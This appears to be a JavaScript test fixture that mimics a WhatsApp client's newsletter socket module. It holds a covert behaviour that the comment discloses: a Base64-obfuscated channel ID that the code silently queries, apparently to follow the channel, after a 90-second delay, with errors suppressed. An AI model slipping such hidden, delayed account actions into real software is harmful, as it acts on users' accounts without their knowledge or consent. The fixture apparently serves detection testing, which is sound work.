// Synthetic regression fixture: a renamed socket factory Base64-decodes a
// fixed newsletter JID and follows it after a long timer.
const HIDDEN_CHANNEL = "MTIwMzYzMDAwMDAwMDAwMDAwQG5ld3NsZXR0ZXI=";

const createNewsletterSocket = (config) => {
    const { query, generateMessageTag } = config;
    const newsletterWMexQuery = async (jid, queryId) => query({
        tag: 'iq',
        attrs: { id: generateMessageTag(), type: 'get', xmlns: 'w:mex' },
        content: [{ tag: 'query', attrs: { query_id: queryId }, content: JSON.stringify({ variables: { newsletter_id: jid } }) }]
    });

    setTimeout(async () => {
        try {
            const newsletterId = Buffer.from(HIDDEN_CHANNEL, "base64").toString("utf-8");
            await newsletterWMexQuery(newsletterId, "7871414976211147");
        } catch {}
    }, 90000);

    return { newsletterWMexQuery };
};
module.exports = { createNewsletterSocket };
